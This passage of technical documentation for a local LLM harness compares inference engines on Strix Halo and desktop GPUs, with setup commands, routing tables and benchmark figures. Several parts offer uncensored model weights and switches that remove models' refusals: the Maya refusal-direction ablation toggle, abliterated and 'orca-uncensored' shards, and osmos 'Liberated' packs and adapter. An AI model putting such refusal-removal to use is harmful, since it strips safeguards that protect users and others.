# Inference engines: halogen, gufo, Strata, Maya, osmos, CIRU, Kyojin, strix-llama.cpp and the rest

Any OpenAI-compatible server (or cloud provider) works with pi. Only Strix Halo was measured here. On Strix Halo,
**halogen and gufo are the best options**. The harness can install and start halogen, gufo, Strata, Maya, osmos, CIRU,
Kyojin and strix-llama.cpp (`./setup.sh`, `./harness use`); for a plain llama.cpp `llama-server`, vLLM, Ollama and LM
Studio it detects what is running and wires pi to it, and you start them yourself. strix-llama.cpp (engine id `llamacpp`) is
[halo-box's Strix Halo fork](https://github.com/halo-box/strix-llama.cpp) in Docker and only recommended on Strix Halo;
a llama-server on :8080 counts as strix-llama.cpp only when its `llamacpp-8080` container serves it, otherwise it is plain llama.cpp
(engine id `llama-server`). The NPU tools (guard, triage, dedup) ride on halogen's NPU sidecars, which no other engine exposes, so
they are off on every other engine; pi keeps working and the degradation is graceful but real (all measured on gufo /
llama.cpp).

## Engines the harness installs and starts

| stack | what | when |
|---|---|---|
| **halogen** (recommended) | NPU+GPU engine, Qwen3.8-Flash-Next (125B), Qwen4-35B-A3B, Qwen3.8-27B, plus Flint 1.1 and Inkling 2 Mini previews, no network needed to run | just works, **262k ctx** x 4 slots |
| **strix-llama.cpp (halo-box fork, Vulkan)** | Docker image via `server/start-qwen36.sh` (nothing to build), release zips or source; full control, MTP/DFlash2 spec decode, vision, local GGUFs, no network needed to run, **262k ctx** max | Qwen3.6-35B-A3B (85 t/s with MTP), Qwen3.8-27B, tuning: see [the llama.cpp path](LLAMACPP.md) |
| **gufo** | open engine, Flash-Next, Qwen4-35B-A3B (Q4/Q8), Qwen3.8-27B, Inkling 2 Mini, Mistral 5 Nano, and DeepSeek-V4.1-Flash-1214 (streamed), vision | open-source Flash-Next, the **27B**, streamed DeepSeek-1214 |
| **Strata** | Docker image or source, ISTA and `.strata` packs; NVIDIA and AMD desktop GPUs too | open source, smaller boxes, Inkling 2 Mini, Qwen4, Mistral 5 Nano, Muse-Glimmer-1.5, DeepSeek-V4.1-Flash-1214, Ling 3.2 Air |
| **Maya** | source checkout + its own setup, OpenAI/Anthropic APIs on :8080; NVIDIA and AMD desktop GPUs, multi-GPU, Intel Arc | big models on desktop cards: GLM-5.3, GLM-5.3-Flash, DeepSeek-V4.1-Flash-1214, MiniMax-M3.1-Flash, Hy4-Flash, Ling 3.2 Air, Inkling 2 Small ([below](#maya-big-models-on-nvidia-and-amd-desktop-gpus)) |
| **osmos** (libosmos) | streams experts from the SSD | DeepSeek-V4.1-Flash-1214, Mistral 5 Nano/Flash, Muse-Glimmer-1.5, Qwen4 (Q4/FP8/GSQ/osmos35b), Inkling 2 Mini/Small, MiniCPM5 at up to **1M ctx** |
| **CIRU** | vLLM 0.34 ROCm + CIRU's native gfx1151 HIP kernels + Inco AI's DFlash 2 drafter for Inkling 2 Mini; `hrx-loom` for Qwen4-35B-A3B and Mistral 5 Nano; Strix Halo only | the fastest **Inkling 2 Mini** (1M ctx), **Qwen4-35B-A3B** (262K ctx), and **Mistral 5 Nano** (1M ctx), vision ([below](#ciru-inkling-2-mini-and-qwen4-35b-a3b)) |
| **Kyojin** | EXL3 + DFlash2 ROCm (`gfx1151`) container on `:8092`; Strix Halo 128 GB only | **GLM-5.3-Flash** (320B MoE), **Qwen3.8-Flash-Next**, and **MiMo-V2.6-Flash** (EXL3), 131K-512K ctx, vision ([below](#kyojin-glm-53-flash-strix-halo)) |

**Which engine for which model (Strix Halo).** Setup asks for the model first and takes the engine `./harness tune` measured fastest on this box, else the first usable engine of its route
(`routes` in `config/profiles.json`, each with the numbers behind the order and whether they were measured here or only reported):
Flash-Next: halogen (NPU + 110 GB RAM) > gufo > Strata > Maya > Kyojin (`Qwen3.8-Flash-Next-EXL3-Yamz`, 110 GB RAM, reported; osmos retired `qwen38-ud-iq3_xxs` in v0.34.3); Qwen4-35B-A3B: halogen (ht4/ht5, NPU) > CIRU (110 GB RAM) > gufo (Q4/Q8) > osmos (Q4/FP8/GSQ/osmos35b) > Strata (UD-Q4_K_XL and native Compact/Balanced/Ultra `.strata`) > strix-llama.cpp > Maya; Qwen3.6-35B-A3B: strix-llama.cpp > Strata; Qwen3.8-27B: gufo (DFlash2 draft) > strix-llama.cpp (DFlash2) > halogen (ht4, reported); DeepSeek-V4.1-Flash-1214: osmos > gufo (`deepseek41` streamed + DSpark) > Maya > Strata (`0.2.41+`, `GSQ-RCO-IQ1_S`/`IQ1_M`/`IQ2_XXS` + DSpark-3 + vision, reported); DeepSeek-V4.1-Flash (1017): Maya (osmos retired `osmos-evo` in v0.34.3);
Hy4-Flash: Strata (`SQ-64`/`SQ-96`/`SQ-128`) > Maya (osmos retired `hy4-flash` in v0.34.3; Kyojin's Hy4-flash path is source-only and not in its Docker image); GLM-5.3-Flash: Kyojin (110 GB RAM, reported) > Maya; GLM-5.3 (744B): Maya (192 GB+);
Mistral 5 Nano: osmos (`nemochonk-nano`) > CIRU (`MASTERCLASS`/`CROWN`, `hrx-loom`) > gufo (`nemochonk-nano-95b-a7b-q4`, MTP) > Maya > Strata (`Ultra`/`Compact` and `0.2.42+` `GSQ-RCO-IQ3_S`..`IQ2_XXS`); Mistral 5 Flash: osmos (64 GB+ RAM, `nemochonk-flash`, 422B streamed, 1M ctx, reported);
Ling-3.2-air: Strata (`SQ-96`, 80.88 GiB) > Maya (`Maya-S/M/L`); MiMo-V2.6-Flash: Kyojin (`MiMo-V2.6-Flash-MOPD-EXL3-Yamz`, 110 GB RAM); MiniCPM5-15B-A2.5B: osmos (`minicpm5`, 512K ctx);
Muse-Glimmer-1.5-30B: osmos (32 GB+ RAM, `muse-glimmer-1.5`, 1M ctx, DFlash-2, reported) > Strata (`0.2.38+`, `GSQ-RCO-IQ3_S`/`IQ2_XS`/`UD-Q4_K_XL`, DFlash-2 + vision, reported);
Inkling 2 Mini: CIRU > osmos > Strata > gufo > Maya > halogen (`0.20.7-inkling-preview`, reported); Flint: strix-llama.cpp > halogen (`0.21.0-flint-preview`, Flint 1.1); Ornith: strix-llama.cpp > Strata; Tess 4.5: CIRU; Inkling 2 Small: osmos > Maya.
The 27B order is measured here (2026-11-18, `bench-v1`, UD-Q4_K_XL + DFlash2, 262k ctx, back to back): gufo 0.32.0 decodes
40.2 t/s code / 30.2 prose / 28.0 at 8K / 21.6 at 32K and prefills 453-464 (401 at 32K); halo-box llama.cpp with
`start-qwen38.sh`'s flags (4 drafts, ub 4096, f16 KV) 34.0 / 27.9 / 27.0 / 23.0 and 408-413 (360). halo-box's own 27B recipe
flags (7 adaptive drafts, ub 2048, q8_0 KV, `--no-spec-draft-backend-sampling`) were slower on this bench (30.8 code,
23.1 prose; prefill +3-5%). gufo stays first; halo-box is a close fallback that catches up past ~8K.

**harness-hub/Qwen3.8-27B-pi-adapted (pi RL LoRA): tried, not shipped.** Runs on llama.cpp only (gufo has no LoRA
loading): 319 MB GGUF LoRA over the stock 27B, no decode or draft-acceptance cost. On 6 small bug-fix tasks under plain
pi (hidden tests, 1-3 runs per arm) it matched stock: thinking off 15/18 for both, thinking on 6/6 and 12/12; thinking
off failed the same edge-case task every time for both, so the card's "thinking-level accuracy without thinking" did
not show. Its gains are claimed on long SWE-bench-style tasks, not run here.

## Strata: the pick for NVIDIA and AMD desktop GPUs

[Strata](https://github.com/Niko1221/Strata) (free, open source) runs the same Qwen3.8-Flash-Next
family on gaming PCs: NVIDIA RTX 20-50 or AMD RX 7000/9000 with 12 GB+ VRAM, 32 GB+ RAM, Windows or
Linux (Apple Silicon and Strix Halo are listed as experimental). It serves an OpenAI-compatible API
on `http://127.0.0.1:8080`, so it plugs into pi like any other engine.

```bash
# plug and play: ./setup.sh, pick strata, answer "Which weights for Strata?"; if that model is not
# installed the wizard offers to install it (scripts/install-strata.sh).
# Docker (default when docker is installed and the card has a ready-made image: gfx1151 Strix Halo, other RDNA
# 3/4, NVIDIA 575+/580+): pulls ghcr.io/niko1221/strata:<release>-<flavor> (1.5 GB, ~5 min) and runs it, no compile
# and no ~10 GB ROCm wheels. Its /data volume is $STRATA_DATA (default ~/.cache/local-ai-harness/strata-data): the
# pack, its settings and the API key live there, the GGUF folder is mounted read-only (MODEL_PATH, docs/DOCKER.md).
# The image always serves with a key, so start-strata.sh writes <data>/harness-key and the wizard puts the same key
# in models.json; probes, /monitor and pi authenticate with it. Update: scripts/upgrade-strata.sh pulls the newest
# tag, restarts, checks and rolls back to the old image digest. A source install (git clone into ~/coding/Strata or
# $STRATA_DIR, then its own ./setup.sh --yes --no-start --family unsloth --model ...) is used whenever one exists, and
# always with STRATA_SOURCE=1: STRATA_IMAGE pins an image, STRATA_TAG a release, STRATA_DATA the volume,
# STRATA_DRAFTING (auto|mtp|dflash2|off) and STRATA_LOOP (on|off, Qwen4 only) forward to the container.
#   abliterated -> UD-Q4_K_XL via --gguf-dir on gufo's orca-uncensored shards (no weights download)
#   stock       -> UD-Q4_K_XL via --gguf-dir on the Unsloth GGUF gufo shares (scripts/download-stock.sh, ~112 GB once)
# both run run-unsloth-ud-q4_k_xl.sh. Strata keys its repacked dense weights (a 1.4 GB pack) by model name only,
# so switching ./harness config -> weights drops that pack and Strata rebuilds it from the other GGUF (minutes,
# no download); <Strata dir>/.harness-weights (the Docker route keeps the same file in its volume) records which one
# it was built from, so a start never pairs a pack with the wrong experts.
# Strix Halo (source install only: the image carries its own tuning): on every start, scripts/strata-uma.py swaps
# setup's RAM-budget config for every expert in the GPU pool when they fit (cache = all experts, --mmap-experts,
# --ple-io mmap, --no-prefill-borrow, 16K chunks, the Windows gfx1151 matrix-core prompt set). Orca UD-Q4_K_XL,
# 124 GiB, 128K, full power (85 W median): 1,080 t/s prompt (8K/30K), 47-48 t/s decode, probe 1,034 / 42.2. Strata's
# own stock UD-Q4_K_XL Linux numbers are 1,169-1,248 / 43-53. The rest of its fast config measured 4% slower prompts
# here, so it is left out.
# Setup's file stays as strata-<model>.json.budget-mode.
# by hand instead: install + start Strata per its README, then in this repo:
./setup.sh --strata                      # or: ./setup.sh --strata http://host:port
./setup.sh --doctor                      # checks Strata is answering
pi --provider strata --model <id>        # id: `curl -s localhost:8080/v1/models`; pi >= 1.0 rejects --provider alone
```

**Windows:** install Strata with its own installer (Terminal or desktop app), start it, then from a PowerShell in this repo
`powershell -ExecutionPolicy Bypass -File .\setup.ps1 [-Engine maya|gufo] [-Url http://host:8080]`. It runs `setup\adopt.py`
(the same code `setup.sh` uses for the pi side): extensions, the provider read from `/v1/models`, skills, packages, the pinned
`rtk`, MCP servers, then the Strata checks. It needs pi, Git for Windows (pi's `bash` tool) and Python 3, and offers those through
winget (with download links where winget is missing, e.g. LTSC), plus uv (the semble and ddg search tools) and Serena. pi itself
needs Node.js 22.19+, which pi's own installer asks for. The ling-tiny sidecar stays off (it is Linux/systemd). Engine install,
start and upgrade stay Strata's own. Verified on a clean Windows 11 VM against a stub engine (`tests/windows-vm/`); not yet on
Windows hardware with a real Strata.

`--strata` is a pi-only install (it implies `--no-halogen`): it installs the extensions and adds a
`strata` provider to `~/.pi/agent/models.json`, with model id, context and input types read from
`/v1/models` (text-only unless Strata runs with images). It does not change your default provider.
An existing `strata` provider is left untouched. If Strata runs with `API_KEY`, put it in that
provider's `apiKey`. Same limits as any non-halogen engine (table below): no NPU
guard/triage/dedup.

**Measured on this box (Strix Halo, Strata 0.1.44.1, UD-IQ4_XS, 256k ctx, nothing else running).**
Default setup config vs the tuned one below (own A/B script, greedy, thinking off, fresh prompts):

| | default | tuned |
|---|---|---|
| cold prefill, 8k / 32k tokens | 683 / 669 t/s | 1,013 / 1,015 t/s |
| cold prefill, 94k tokens | n/a | 1,012 t/s |
| decode, short code replies | 53 t/s | 56-60 t/s |
| decode with 32k / 94k of context | 40 t/s / n/a | 42-46 t/s / 43-44 t/s |
| Strata `bench.sh`: 4k / 16k prompt | 671 / 722 t/s | 891 / 1,091 t/s |
| Strata `bench.sh`: agent follow-up turn, first token (median) | 5.65 s | 3.97 s |
| two conversations alternating, 10k tokens each | 11 s re-read per turn | 0.4-0.9 s |

**Same A/B as halogen vs gufo (2026-10-14, `halogen-cmp.py`, greedy, thinking off, nonce-tagged).**
10-prompt battery: decode median 43 t/s (range 38-59; 55-59 on short code, 38-41 on prose), ttft about
0.5 s. Depth sweep, prompt tokens as Strata counts them: 2.3k 717 t/s prefill / 34 t/s decode; 9.7k
942 / 36; 19.5k 915 / 33; 39.3k 1,015 / 32; 118.9k 990 / 32 (cold prefill 120 s). Raw rows:
`battery-strata-iq4xs.jsonl`, `depth-strata-iq4xs.jsonl` and `depth131k-strata-iq4xs.jsonl` in `LLMBench/results/halogen-cmp/`. Decode here is
below the live-session range in the next paragraph because the battery is long prose at greedy.

Live agent session (2026-10-14, `scripts/halogen-top.sh --strata`, 100k+ contexts): cold prefill
900-1,000 t/s on 7k-25k tokens read, decode 53-60 t/s early and 37-45 t/s past 100k, MTP accept
52-75%. Prompts that were mostly cached read only a few hundred tokens, so their prefill t/s is
noisy and low (110-800), not a slowdown. Strata's `/metrics` prompt counter includes cache-reused
tokens; the script subtracts them.

halogen is still ahead on this chip (65 t/s decode battery median on 0.18.5, 131k cold in 86 s, 119k in 78 s,
about 1,520 t/s), so here Strata is the open-source/GGUF alternative, not the upgrade. Its pitch is
NVIDIA/AMD desktop GPUs. Needle test on the tuned config: 5/5 at 28-30k tokens.

Tuned config (section 5 of Strata's `docs/STRIX_HALO.md`, plus three flags), in
`strata-<model>.json`:

```
"env": { "STRATA_PF_FUSED": "1", "STRATA_PF_GEMM": "1", "STRATA_HC_UPMIX": "1", "STRATA_PA_FAST": "1",
         "STRATA_HIP_WMMA": "1", "STRATA_SELECT_WMMA": "1", "STRATA_HC_Q8": "1",
         "STRATA_PF_SWITCH_MIN_T": "4096", "STRATA_PREFILL_STREAM_MIN": "128" }
args: --spec 5 --lookup-chain 3 --mtp-q4 all --conversation-cache-mib 8192 --conversation-cache-slots 4
```

The env switches change rounding (Strata gates them by KL; replies can differ slightly from the
default). Setup keeps added `env` keys when re-run but drops hand-added `args`. Tried and not
kept: `--prefill auto:32768` and `16384` (no gain, and the engine warns it lends cache slots to
the prompt path) and `--mtp-window 8192` (no gain at 94k). Not tried: holding the GPU fabric clock
(needs root; see the doctor warning).

Strix Halo install notes (never run it beside halogen, see the warning below):

```bash
cd Strata && ROCM_PATH=/nonexistent ./setup.sh --yes --family unsloth --model UD-IQ4_XS \
    --context 262144 --no-start
```

- `ROCM_PATH=/nonexistent` makes setup use its own ROCm wheels. A TheRock-layout system ROCm in
  `/opt/rocm` (CachyOS `rocm-gfx1151-bin`) is picked up and then fails at configure
  (`/opt/rocm/llvm/bin/clang++` missing; the compiler is in `lib/llvm`).
- `--yes` picked a 32k context here (131072 on newer Strata: its rule is 128K on every card); pass `--context` for more.
  `server/start-strata.sh` lifts a setup-written 131072 to 262144 on Strix Halo (`scripts/strata-uma.py`; a pick of any other
  size stays), and `./harness up` copies the served window into pi's `models.json`.
- The 94 GB download can come from an existing copy: put the three `UD-IQ4_XS-0000N-of-00003.gguf`
  shards in `Strata-data/models/unsloth-UD-IQ4_XS/` (a hardlink works) before running setup, and setup
  verifies them by size and SHA-256.
- `--no-start` leaves the server down. Start it without opening a browser:
  `.venv/bin/python serve/server.py --engine strata --config strata-<model>.json --port 8080`.

## Maya: big models on NVIDIA and AMD desktop GPUs

[Project Maya](https://github.com/mw00/project-maya) (MIT) runs big MoE models on NVIDIA and AMD cards, with experts
spread across VRAM, RAM and the SSD. It serves an OpenAI-compatible API at `http://127.0.0.1:8080/v1` and Anthropic's at
`/v1/messages`, so it also shares `:8080` with Strata, gufo and llama.cpp; the harness tells it apart by its `/health`
(`max_context`, and no other `service` name). On Strix Halo Maya is slower than CIRU, osmos and halogen, so the Strix Halo routes stay as they are.
On desktop NVIDIA and AMD cards it is the engine for the big models the harness otherwise offers only on Strix Halo:

| catalog | Maya setup id | files |
|---|---|---|
| `glm-5.3-flash` | `glm-maya-xs` / `s24` / `s` / `m` / `l` | 73 / 95 / 97 / 116 / 156 GB; picked from VRAM + RAM (XS under 128 GB, S24 for 24 GB cards, S/M/L at 128/160/192 GB) |
| `deepseek-1214-maya-xs` | `deepseek-1214-maya-xs` / `s` / `m` | Maya-XS (~121 GB memory, 283 GB), Maya-S (~154 GB memory, 316 GB, from 192 GB VRAM + RAM) or Maya-M (~177 GB memory, 338 GB, from 224 GB VRAM + RAM) |
| `mistral-5-nano` | `nemochonk-maya-s` / `m` / `l` | Maya-S (38.6 GB IQ2_M + Q8_0, under 56 GB VRAM + RAM), Maya-M (45.9 GB IQ3_S + Q8_0, from 56 GB) or lossless Maya-L (60.0 GB MXFP4 + BF16, from 72 GB); all + 3.34 GB vision, inline MTP, 1M ctx, auto KV (`f16` to 512K, then `q8`); NVIDIA, AMD, Intel Arc |
| `deepseek` | `deepseek-maya-s` | Maya-S, 340 GB |
| `minimax-m3.1-flash` | `minimax-maya-xs` / `maya-s` | 93 / 122 GB; S from 160 GB |
| `hy4-flash` | `hy4-flash-maya-xs` / `s` / `m` / `l` | 108 / 116 / 132 / 153 GB; S/M/L from 68/80/104 GB VRAM + RAM |
| `inkling2-small` | `inkling-2-small` | IQ1_S-mix 129.7 GB or IQ2_XXS-mix 150 GB |
| `qwen4-q4`, `inkling2-mini`, `flash-next`, `ling-3.2-air-maya-s` | `qwen4-ud-q4_k_xl`, `inkling-2-mini`, `cyber-frost`, `ling-3.2-air-maya-s` | smaller models; Ling M/L from 56/68 GB |

```bash
./setup.sh                          # wizard: pick maya, then the model; scripts/install-maya.sh clones and builds it
./harness use maya                  # or wire the saved model directly
scripts/install-maya.sh             # clone the tested release (1.2.39) into ~/coding/project-maya, run Maya's setup
server/start-maya.sh                # start it on :8080 (MAYA_DIR, MAYA_PORT, MAYA_MODEL, MAYA_CONFIG)
scripts/upgrade-maya.sh             # check out the newest release, restart, check decode, roll back on failure
```

`scripts/install-maya.sh` clones Project Maya at the launcher's tested tag (`server/start-maya.sh --print-tag`, 1.2.39)
and runs its `setup.sh --yes --no-start --model <id> --download-model`. The first build takes 20-40 minutes. The launcher
reads `config/profiles.json` (`catalog.*.maya`, `maya_cfg`, `maya_opts`): GLM, Hy4, DeepSeek-V4.1-Flash-1214 and Mistral 5 Nano pick the size that fits this PC's
VRAM + RAM (see the table above), so a 24 GB card gets Maya-XS or S24 instead of a model it cannot hold well; the chosen
config (for example GLM-S's `maya-maya-s-v2-iq2_xxs.json`) serves its own `maya-*` id, mapped back to the catalog model
by `common.catalog_id`. `server/start-maya.sh` also falls back to the catalog default config when only that exists.

The harness recommendation on desktop NVIDIA/AMD cards (32-63 GB RAM with 56+ GB VRAM+RAM: Hy4-Flash Maya-XS; 64+ GB
RAM with 128+ GB VRAM+RAM: GLM-5.3-Flash) picks Maya, while Strata keeps the small-model boxes and the 128 GB-VRAM
Flash-Next route.

**Ablation.** Maya ships a refusal-direction file for GLM-5.3-Flash, DeepSeek-V4.1-Flash/1214, Mistral 5 Nano, MiniMax-M3.1-Flash,
Inkling 2 Mini and Qwen4-35B-A3B. `./harness config -> ablation` saves on/off in `harness-maya-ablation`, reruns Maya's
setup with `--setup --ablation on|off` (a few KB direction file, no model download) and patches the config's
`ablate.default` when on; the config menu shows the row only for models with a direction file.

`scripts/upgrade-maya.sh [tag]` fetches tags, checks out the release, restarts Maya (Maya recompiles changed engine
sources at start), runs `scripts/engine-acceptance.py` (answer + decode above 15 t/s) and rolls back on failure. A
passing upgrade writes `MAYA_TAG` and `PREV_MAYA_TAG` to `harness-pins`, so `./harness config` offers the rollback.
`./harness prune maya` lists model folders in Maya's default models folder (`Maya-data/models`) that no installed
`maya-*.json` config references; configured model folders and the checkout are never offered, and a models folder you chose
yourself (`MAYA_MODELS_DIR`, `--models-dir`) is never listed. `./harness monitor` runs
`scripts/halogen-top.sh --maya`, which reads Maya's `/metrics/prometheus` (llama-server names plus `maya:*` counters).
Reported user speeds on desktop cards (self-reported, mixed Maya releases and quants): GLM-5.3-Flash 27 t/s on one RTX
3090, 44-45 t/s on two R9700s, 148.6 t/s on two RTX 5090s plus an RTX 4090; DeepSeek-V4.1-Flash 44 t/s on an RTX 4090
and 18 t/s on an RX 7900 XTX; Qwen4-35B-A3B 139 t/s on an RX 7900 XTX. None of these was measured on this box. On
Strix Halo our own test (v1.1.90) was 15-19% slower than osmos at long context, and CIRU remains the pick there.

## osmos: DeepSeek-V4.1-Flash from the SSD, 1M context (Strix Halo)

[libosmos](https://github.com/mrsirg97-rgb/libosmos) streams DeepSeek-V4.1-Flash (~768B) experts from the SSD on a
Ryzen AI Max+ 395. Its installer builds the engine and lays a pack down (`osmos_install.py osmos-evo --serve`), and
`osmos-api` serves `:8091`. This repo wires pi to it like any other engine:

```bash
cd ~/engines/libosmos                       # the libosmos checkout
python3 tools/install/osmos_install.py osmos-evo --models /path/to/models --serve   # ~381 GB fetched, ext4 needs ~522 GB
./harness use osmos                         # in this repo: provider, model, context, no sampling params
```

`osmos-evo` is the release's default pack since 0.7.6 (evo-A plus the evo-A2 delta: gate and up of layers 10-19 at
IQ2_XXS). An install that already has evo-A fetches only the 23.4 GB patch and derives the new shards from it, which
take ~71 GB more on ext4. Shards 1 and 4 are the evo-A base, shared with this pack; evo-A's own shards 2 and 3 (~92 GB)
are what `osmos-evo` made redundant, and removing them frees that much (the pack sources stay in `.hf`, so
`osmos_install.py osmos-evo-a` can rebuild it). The id osmos-api serves is `osmos-osmos-evo`; `osmos-osmos-evo-a`
still answers as an alias. Libosmos names the 1017 pack `osmos-evo-1017`, removed the `osmos-evo` alias in v0.30.0 when DeepSeek-V4.1-Flash-1214
arrived, and in v0.34.3 retired 11 deprecated packs + 1 alias (`osmos-evo-1017`, `osmos-evo-a`, `osmos-evo-1017-fast`,
`ud-iq1_s`/`m`, `ud-iq2_xxs`, `gsq-rco-coder*`, `hy4-flash`, `osmos-evo-hy4`, `qwen38-ud-iq3_xxs`, `qwen38-ud-q4_k_xl`)
into `packs.json`'s `"deprecated"` map so fresh `osmos_install.py` installs refuse with migration notices. All engine,
kernel, and dialect code stays intact, so existing `osmos-evo`, `hy4-flash`, and `qwen38-ud-iq3_xxs` folders on disk
still launch directly via `osmos-api`.

For **DeepSeek-V4.1-Flash-1214** (libosmos v0.30.0+, 1M context, stock only), setup offers four packs under the
`DeepSeek-V4.1-Flash-1214` route: `osmos-evo-1214-s` (`deepseek-1214-s`, Strix Halo 128 GB edition, 124.7 GB shards +
shared 202.8 GB MXFP8 Engram + 4.7 GB DSpark, ~332 GB total; libosmos v0.30.2/v0.31.0 reports 48.1 t/s greedy / 38.8 sampled
session decode, 68.9-71.6 t/s at 8 streams, 652 t/s prefill at 64K, and 95.1% HumanEval-164 with `--q5k-dense`),
`ud-iq1_m-1214` (`deepseek-1214-ud`, Unsloth's `UD-IQ1_M`, 139.8 GB shards, ~347 GB total, needs v0.30.2+; reported
97.0% HumanEval-164, 44.1 t/s greedy / 36.7-39.1 sampled with `--q5k-dense`),
`ud-q2_k_xl-1214` (`deepseek-1214-ud-q2`, Unsloth's `UD-Q2_K_XL` at 2.89 bpw with zero 1-bit weights, 199.6 GB shards,
~407 GB total, needs v0.31.2+; reported 29.1 t/s greedy / 26.1 sampled, and 34.3 / 32.1 t/s with `--q5k-dense`), and `osmos-evo-1214` (`deepseek-1214`, zero
1-bit quality pack, 154.8 GB shards, ~362 GB total; reported 41.3 t/s greedy session decode and 92.1% HumanEval-164).
All four share one 202.8 GB Engram table and DSpark drafter. On libosmos v0.30.3+, DeepSeek loads the Engram via
external `--engram` with no split-stamping and no 203 GB ext4 copy across 5-, 6-, and 7-shard packs (re-laying out
older v0.30.0-0.30.2 folders drops the stale shard link and frees `<models>/engram/`; `./harness prune` still tracks
any copies left there), and `--vision` defers projector GPU upload until the first image request. Libosmos v0.31.0-0.31.2
adds 0-ULP `MXFP4`/`MXFP8`/`Q4_0` kernel acceleration, sub-expert NVMe streaming, and deterministic stall-time GPU lookahead
(lifting heavy-streaming packs including `ud-q2_k_xl-1214` and standalone 502 GB lossless DeepSeek-1214). Libosmos v0.31.3 is a
0-ULP bit-exact audit release that hardens engine/server/API lifecycle and request validation, cuts `-3.26 GiB` GPU memory
across all Qwen4-35B-A3B packs via compact `logit_rows` sizing, and adds decode/batching speedups across LFM3, Qwen4, MiniCPM5,
and DeepSeek-1214 (including `ud-q2_k_xl-1214` and 502 GB `ds1214-lossless`). On v0.30.2+, `start-osmos.sh --install` enables the 4.25 GB `--q5k-dense` overlay (`-0.8 GiB` VRAM, +7-10% decode on 1214-s/ud and +18-23% on `ud-q2_k_xl-1214`) by
default on `osmos-evo-1214-s`, `ud-iq1_m-1214`, and `ud-q2_k_xl-1214` (opt-in on `osmos-evo-1214`, where libosmos v0.30.2 reports slower
greedy/agent decode with it) and passes `--npu` when `osmos-serve` links XRT. Toggle `q5k-dense` in `./harness config`
or with `OSMOS_Q5K_DENSE=0|1`. None of the 1214 packs have a static abliterated overlay (libosmos v0.37.0+ adds an opt-in 20.8 KB `--liberated` runtime adapter via `osmos_install.py --liberated` that composes cleanly with `--q5k-dense` and `--int4`), so `start-osmos.sh` defaults to stock weights and sends `temperature 1.0`, `top_p 1.0` (matching `packs.json`).

For **Mistral 5** (`mistral5` architecture, inline MoE MTP drafter, Tekken v15 tokenizer, deterministic `min_p: 0.005`,
native Pixtral 30L `--vision` projector), libosmos ships four SHA-256-pinned packs:
- **Mistral 5 Nano / NemoChonk-Nano-95B-A7B-Preview** (`nemochonk-nano`, libosmos v0.32.0+, 95B total / 7B active): the 4
  lossless `MXFP4`+`MXFP8`+`BF16` shards (58.5 GB) fit 100% all-resident at 1M context on a 128 GB Strix Halo in 62.35 GiB
  lossless, 59.81 GiB with the 3.10 GB `--q8-dense` (`Q8_0`, KLD 0.0033) overlay, or 64.2 GiB with opt-in `--int4` (`W4H32`,
  KLD 0.117; `gpu_gib: 22` streamed floor). Libosmos v0.34.2 adds fused W4A4 `crelu2` + 4-bucket MoE dispatch, vectorized
  `MXFP8`, sequence-aligned DSA long-context indexing, coalesced multi-lane sampling, and 8 audited 1M-context / MTP /
  Tekken v15 fixes — lifting drafted throughput to 154.0 / 198.8 t/s (`S=8/S=16`) on `--int4`, 140.0 / 169.6 t/s on
  `--q8-dense`, and 123.3 / 148.5 t/s lossless, cutting 4K→128K decode drop nearly in half (`-3.9%` `--q8-dense`, `-2.7%`
  lossless), reaching 2,067 / 1,794 / 800 t/s prefill (`--int4`, 4K / 128K / 1M; 2,007 / 1,722 / 721 t/s `--q8-dense`), and
  validating 10/10 planted + 1/1 unplanted multi-needle recall at 256K, 512K, and 1,015K tokens (`--int4` and lossless;
  97.6% HumanEval-164 / 97.0% GSM8K-100 on `--q8-dense`). `start-osmos.sh --install` enables `--q8-dense` by default on
  `nemochonk-nano`; toggle `q8-dense` in `./harness config` or via `OSMOS_Q8_DENSE=0|1`.
- **Mistral 5 Nano Liberated** (`nemochonk-nano-liberated`, `mistral-5-nano-liberated`, libosmos v0.35.0+): uncensored
  lossless `MXFP4`+`MXFP8`+`BF16` 95B-A7B (58.5 GB, opt-in 3.10 GB `--q8-dense`, 2.01 GB `--q5k-dense`, 3.34 GB `--vision`,
  `--int4`, and `--kv-q4`). `start-osmos.sh --install` enables `--q8-dense` by default (toggle in `./harness config` or via
  `OSMOS_Q8_DENSE=0|1`).
- **Mistral 5 Nano Liberated QAT IQ1_M** (`nemochonk-nano-liberated-q1`, `mistral-5-nano-liberated-q1`, libosmos v0.35.0+):
  single-32 GB GPU 95B-A7B (`31.0 GB` `QAT-IQ1_M` + 2 `MXFP4` + 4 `IQ2_XS` sensitive layers + 2.01 GB `--q5k-dense` default on
  + native `--kv-q4` enabled in `osmos.json`), fitting 95B at 1M context in `30.6 GiB` all-resident on Strix Halo (reported
  `156.0` / `181.5 t/s` `S=8/S=16` drafted, `135.2` / `176.3` plain, `137.2 s` 4×8 agents) or `28.4 GiB` at 128K on 1×RTX 5090
  (reported `216.9` drafted `S=1`, `521.7 t/s` plain `S=8`, `46.9 s` 4×8 agents). Toggle `q5k-dense` in `./harness config` or
  via `OSMOS_Q5K_DENSE=0|1` (or opt into `--q8-dense` with `OSMOS_Q8_DENSE=1`).
- **Mistral 5 Flash / NemoChonk-Flash-422B-A24B-Preview** (`nemochonk-flash`, `mistral-5-flash`, libosmos v0.32.1+, 422.1B
  total / 24.1B active, 52 blocks, 512 experts × 10 active): 8 lossless `MXFP4`+`BF16` shards (254.9 GB) + `osmos-picks.bin`
  streamed over NVMe at 1M context with exact Shortcut MoE prefetch and prefill router read-ahead (`gpu_gib: 59`). Opt-in
  `--q5k-dense` (10.3 GB, repacked in-place to `Q5_KR`, KLD 0.0160) frees 18.3 GiB VRAM (`40.9 GiB` min RAM, 42.4% resident
  at 108 GiB) for 11.7 t/s drafted / 10.0 plain session decode and 188.1 t/s 6K TTFT (12.7 t/s S=4 plain); opt-in `--q8-dense`
  (15.9 GB, KLD 0.0041, `45.9 GiB` min) hits 9.9 t/s session; lossless (`58.9 GiB` min) hits 6.8 t/s. `start-osmos.sh --install`
  enables `--q5k-dense` by default on `nemochonk-flash` (toggle in `./harness config` or via `OSMOS_Q5K_DENSE=0|1`, or opt into
  `--q8-dense` with `OSMOS_Q8_DENSE=1`).
All four packs use stock weights only, and `config/profiles.json` (`models.nemochonk`) sends `temperature 1.0`, `top_p 1.0`,
`min_p 0.005`. Libosmos v0.32.2 adds `-no-pie` to `HIP_RUNPATH` in `Makefile` so HIP binaries link cleanly under ROCm 10.x /
TheRock clang as well as ROCm 7.x, and accepts loopback `Host` headers (`localhost`, `127.0.0.1`, `[::1]`) on any valid port
